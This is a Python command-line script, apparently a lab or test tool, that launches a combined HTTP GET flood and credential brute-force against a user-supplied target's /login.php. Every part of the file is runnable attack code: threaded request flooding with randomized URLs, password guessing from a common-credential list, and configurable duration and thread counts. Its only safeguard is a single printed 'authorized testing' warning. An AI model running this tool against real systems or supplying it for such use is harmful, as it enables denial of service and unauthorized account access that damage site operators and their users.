#!/usr/bin/env python3
"""
Combined DDoS + Bruteforce Attack Tool
Simulates realistic attack scenario
"""

import requests
import threading
import time
import argparse
import random

class CombinedAttack:
    def __init__(self, target, port=80):
        self.target = target
        self.port = port
        self.ddos_count = 0
        self.bruteforce_count = 0
        self.lock = threading.Lock()
        
    def ddos_worker(self, duration):
        """HTTP GET flood worker"""
        end_time = time.time() + duration
        while time.time() < end_time:
            try:
                url = f"http://{self.target}:{self.port}/?r={random.randint(1, 999999)}"
                requests.get(url, timeout=2)
                with self.lock:
                    self.ddos_count += 1
                time.sleep(random.uniform(0.05, 0.2))
            except:
                pass
    
    def bruteforce_worker(self, duration):
        """HTTP POST bruteforce worker"""
        end_time = time.time() + duration
        usernames = ['admin', 'root', 'user', 'test']
        passwords = ['password', '123456', 'admin', 'letmein']
        
        while time.time() < end_time:
            try:
                url = f"http://{self.target}:{self.port}/login.php"
                data = {
                    'username': random.choice(usernames),
                    'password': random.choice(passwords),
                    'submit': 'Login'
                }
                requests.post(url, data=data, timeout=2)
                with self.lock:
                    self.bruteforce_count += 1
                time.sleep(random.uniform(0.2, 0.5))
            except:
                pass
    
    def run(self, duration=20, ddos_threads=30, bf_threads=20):
        """Run combined attack"""
        print(f"\n🚀 Combined DDoS + Bruteforce Attack")
        print(f"[*] Target: {self.target}:{self.port}")
        print(f"[*] Duration: {duration}s")
        print(f"[*] DDoS threads: {ddos_threads}")
        print(f"[*] Bruteforce threads: {bf_threads}")
        print("=" * 60)
        
        # Create threads
        threads = []
        for _ in range(ddos_threads):
            t = threading.Thread(target=self.ddos_worker, args=(duration,))
            threads.append(t)
        
        for _ in range(bf_threads):
            t = threading.Thread(target=self.bruteforce_worker, args=(duration,))
            threads.append(t)
        
        # Start attack
        start_time = time.time()
        print(f"\n⚡ Attack started at {time.strftime('%H:%M:%S')}")
        
        for t in threads:
            t.start()
        
        # Wait for completion
        for t in threads:
            t.join()
        
        elapsed = time.time() - start_time
        total = self.ddos_count + self.bruteforce_count
        
        print(f"\n✅ Attack completed!")
        print(f"   DDoS requests: {self.ddos_count:,}")
        print(f"   Bruteforce attempts: {self.bruteforce_count:,}")
        print(f"   Total: {total:,} requests")
        print(f"   Time: {elapsed:.1f}s")
        print(f"   Rate: {total/elapsed:.1f} req/s")

def main():
    banner = """
╔══════════════════════════════════════════════════════════╗
║        COMBINED DDoS + BRUTEFORCE ATTACK TOOL            ║
╚══════════════════════════════════════════════════════════╝
"""
    print(banner)
    print("[!] WARNING: Use only for authorized testing\n")
    
    parser = argparse.ArgumentParser(description='Combined Attack Tool')
    parser.add_argument('target', help='Target IP address')
    parser.add_argument('-p', '--port', type=int, default=80, help='Target port')
    parser.add_argument('-d', '--duration', type=int, default=20, help='Attack duration (seconds)')
    parser.add_argument('--ddos-threads', type=int, default=30, help='DDoS threads')
    parser.add_argument('--bf-threads', type=int, default=20, help='Bruteforce threads')
    
    args = parser.parse_args()
    
    attacker = CombinedAttack(args.target, args.port)
    attacker.run(
        duration=args.duration,
        ddos_threads=args.ddos_threads,
        bf_threads=args.bf_threads
    )

if __name__ == '__main__':
    main()
